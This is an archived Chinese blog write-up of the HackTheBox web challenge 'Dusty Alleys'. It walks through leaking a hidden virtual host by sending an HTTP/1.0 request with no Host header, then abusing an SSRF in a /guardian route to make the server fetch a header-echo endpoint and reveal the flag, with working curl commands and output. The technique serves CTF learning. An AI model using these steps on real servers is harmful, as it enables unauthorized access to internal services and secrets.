---
title: HTB-Dusty Alleys
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/htb-dusty-alleys
published_at: '2025-09-23'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- wp
summary: '题目描述 In the dark, dusty underground labyrinth, the survivors feel lost and their resolve weakens. Just as despair
  sets in, they notice a faint light:'
license: 版权归原作者所有
content_hash: sha256:67a288c6cbb6463ae254f378539f54501376e68b70bbaaf36b20816cf02c43e6
---

> **原文标题**：HTB-Dusty Alleys
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/htb-dusty-alleys>
> **发布日期**：2025-09-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-09-23*

更新于
*2025-09-
23*

作者
*ENOCH*

*16~20 分钟*
阅读

## **题目描述**

In the dark, dusty underground labyrinth, the survivors feel lost and their resolve weakens. Just as despair sets in, they notice a faint light: a dilapidated, rusty robot emitting feeble sparks. Hoping for answers, they decide to engage with it.

## **分析**

先看nginx

```nginx
server {
        listen 80 default_server;
        server_name alley.$SECRET_ALLEY;
​
    location / {
        root /var/www/html/;
        index index.html;
    }
​
        location /alley {
                        proxy_pass http://localhost:1337;
                        proxy_set_header Host $host;
                        proxy_set_header X-Real-IP $remote_addr;
                        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
                        proxy_set_header X-Forwarded-Proto $scheme;
        }
​
        location /think  {
                        proxy_pass http://localhost:1337;
                        proxy_set_header Host $host;
                        proxy_set_header X-Real-IP $remote_addr;
                        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
                        proxy_set_header X-Forwarded-Proto $scheme;
​
                        }
}
​
server {
        listen 80;
                server_name guardian.$SECRET_ALLEY;
​
        location /guardian {
                        proxy_pass http://localhost:1337;
                        proxy_set_header Host $host;
                        proxy_set_header X-Real-IP $remote_addr;
                        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
                        proxy_set_header X-Forwarded-Proto $scheme;
        }
}
```

可以看到，正常我们应该是访问不到`/guardian`的，因为不知道`$SECRET_ALLEY`

看看这个路由是干什么的

```javascript
router.get("/guardian", async (req, res) => {
  const quote = req.query.quote;
​
  if (!quote) return res.render("guardian");
​
  try {
    const location = new URL(quote);
    const direction = location.hostname;
    if (!direction.endsWith("localhost") && direction !== "localhost")
      return res.send("guardian", {
        error: "You are forbidden from talking with me.",
      });
  } catch (error) {
    return res.render("guardian", { error: "My brain circuits are mad." });
  }
​
  try {
    let result = await node_fetch(quote, {
      method: "GET",
      headers: { Key: process.env.FLAG || "HTB{REDACTED}" },
    }).then((res) => res.text());
​
    res.set("Content-Type", "text/plain");
​
    res.send(result);
  } catch (e) {
    console.error(e);
    return res.render("guardian", {
      error: "The words are lost in my circuits",
    });
  }
});
​
```

可以看到，这个路由检测quote参数并fetch，存在ssrf漏洞，而且headers包含flag

另外，`/think`路由很有意思

```
router.get("/think", async (req, res) => {
  return res.json(req.headers);
});
```

这个会返回所有的headers值

现在就很清晰了，我们需要想办法访问`/guardian`然后ssrf到`think`来获取flag

问题是，怎么访问到`/guardian`

host头也算头，只需要使用http1.0，即可不发送host头，但是nginx会帮忙路由到default_server，也就是`alley.$SECRET_ALLEY`

这时候便能泄露`$SECRET_ALLEY`

```auto
root@enoch:~# curl -H "Host:" --http1.0 http://94.237.56.64:33349/think
{"host":"alley.firstalleyontheleft.com","x-real-ip":"10.30.18.155","x-forwarded-for":"10.30.18.155","x-forwarded-proto":"http","connection":"close","user-agent":"curl/7.81.0","accept":"*/*"}
```

然后带上host访问`/guardian`进行ssrf即可

```
root@enoch:~# curcurl -H "Host: guardian.firstalleyontheleft.com" --http1.0 "http://94.237.56.64:33349/guardian?quote=http://localhost:1337/think"
{"key":"HTB{xxxx_xx_xx_xxxx_xxxx}","accept":"*/*","user-agent":"node-fetch/1.0 (+https://github.com/bitinn/node-fetch)","accept-encoding":"gzip,deflate","connection":"close","host":"localhost:1337"}
```

> 挺简单一道题，下次再这么简单还是不发出来了吧（
>
> 但是确实学到了http降级这一操作

[hackthebox](/categories/hackthebox)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[2月 22, 2026

#### HTB Return

Return 拿shell 先简单nmap看看开放了什么常用端口 # nmap 10.129.242.236
PORT     STATE SERVICE
53/tcp   open domain
80/tcp   open http
88/tcp   open kerberos-sec
13](/archives/htb-return)

[2月 14, 2026

#### HTB Timelapse

先nmap PORT     STATE SERVICE           VERSION
53/tcp   open domain           Simple DNS Plus
88/tcp   open kerberos-sec     Microsoft Windows](/archives/htb-timelapse)

[2月 12, 2026

#### HTB Support

先nmap一下 # nmap -sS -sV -A -Pn 10.129.250.29
<...>
PORT     STATE SERVICE       VERSION
53/tcp   open domain       Simple DNS Plus
88/tcp   open ker](/archives/htb-support)

[下一篇

SunShineCTF 2025](/archives/sunshinectf-2025)
[上一篇

crewCTF 2025 wp](/archives/crewctf-2025-wp)
